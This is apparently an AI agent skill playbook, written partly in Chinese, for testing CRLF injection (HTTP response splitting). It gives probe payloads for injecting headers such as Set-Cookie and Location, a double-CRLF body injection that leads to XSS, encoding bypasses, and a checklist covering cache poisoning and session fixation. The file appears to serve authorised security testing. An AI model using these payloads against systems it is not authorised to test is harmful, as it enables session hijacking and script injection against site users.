---
name: crlf-injection
description: >-
  CRLF injection playbook. Use when user input reaches HTTP response headers, Location redirects, Set-Cookie values, or log files where carriage-return/line-feed characters can split or inject content.
---

> **P3-CORE-SPLIT**：本 playbook 已拆分为薄核心 + 参考文件。完整利用场景/绕过/链路/代码模式见 `references/crlf-injection_details.md`；本文件只保留**可执行核心**（网页流适配 · 速查 · 核心概念 · 检测 · 测试清单）。具体利用步骤按需 Read 该参考文件。

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。


> **本类 secbrowser 验证思路**：① **区分三种 CRLF 位置**：**响应头注入**（污染 `Location`/`Set-Cookie`，危害最大）→ **响应体注入**（污染页面/JS）→ **请求头回显**（日志注入）。先确定注入点能落在哪一类。
> ② **构造**：参数里送 `%0d%0a`（URL 编码）或直接换行符；常见变体——单注入 `%0d%0a`、双注入 `%0d%0a%0d%0a`（分隔多个头）、`%0d%0aSet-Cookie:x=y`（种 Cookie）、`%0d%0aLocation:https://evil`（开放重定向变体）。用 `intruder.run` 带这些列表批量跑。
> ③ **判成功信号**：`repeater.send` 的**响应头里出现我没发过的头**（看 `browser.packetDetail` 的完整响应头或 `repeater.send` 返回的 headers）——这是唯一可靠信号。
> ④ **失败换维度**：不生效时换**维度**：换注入位置（path/query/body/header/cookie）→ 换编码（双重编码 `%250d%250a`）→ 换 URL 规范化行为（部分框架会先解码校验再拼接）→ 看是否走了重定向（用 `browser.navigateAndCapture` 跟完整跳转链）。
> ⑤ **合规红线**：只用无害头名（如 `X-Test: 1`）与自有域名，**不注入 `Set-Cookie` 真实会话、不投毒缓存**。

**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

### 速查（基于原文）
- 触发关键词：用户输入进响应头；Location 重定向；Set-Cookie 值；日志文件（CRLF 拆分/注入）
- 核心检测：
```text
%0D%0ANew-Header:injected
```
- 验证要点：
  - 在 redirect URL 参数、Set-Cookie 名/值路径中注入 `%0D%0A`
  - 试双 CRLF 做 body 注入 → XSS
  - 测试编码绕过：双重编码、Unicode（%E5%98%8D%E5%98%8A）、仅 LF（%0A）
  - 检查响应是否可缓存 → 缓存投毒；测试 User-Agent/Referer 日志注入与 Set-Cookie 会话固定

# SKILL: CRLF Injection — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: CRLF injection (HTTP response splitting) techniques. Covers header injection, response body injection via double CRLF, XSS escalation, cache poisoning, and encoding bypass. Often overlooked by scanners but chains into XSS, session fixation, and cache attacks.

## 1. CORE CONCEPT

CRLF = `\r\n` (Carriage Return + Line Feed, `%0D%0A`). HTTP headers are separated by CRLF. If user input is reflected in a response header without sanitization, injecting CRLF characters creates new headers or even a response body.

```
Normal: Location: /page?url=USER_INPUT
Attack: Location: /page?url=%0D%0ASet-Cookie:admin=true
Result: Two headers — Location + injected Set-Cookie
```

---

## 2. DETECTION

### Basic Probe

```text
%0D%0ANew-Header:injected

# In URL parameter:
https://target.com/redirect?url=%0D%0AX-Injected:true

# Check response headers for "X-Injected: true"
```

### Double CRLF — Body Injection

Two consecutive CRLF sequences end headers and start body:

```text
%0D%0A%0D%0A<script>alert(1)</script>

# Result:
HTTP/1.1 302 Found
Location: /page

<script>alert(1)</script>
```

---

## 7. TESTING CHECKLIST

```
□ Inject %0D%0A in redirect URL parameters
□ Inject %0D%0A in Set-Cookie name/value paths
□ Try double CRLF for body injection → XSS
□ Test encoding bypasses: double-encode, Unicode (%E5%98%8D%E5%98%8A), LF-only (%0A)
□ Check if response is cacheable → cache poisoning
□ Test in User-Agent / Referer for log injection
□ Test CRLF + Set-Cookie for session fixation
□ Verify if Location header can be injected in 302 responses
```

> 具体载荷/命令/利用步骤（§3 利用场景、§4 过滤器绕过、§5 真实利用链、§6 常见漏洞代码模式）见 `references/crlf-injection_details.md`（需要时显式 Read）。
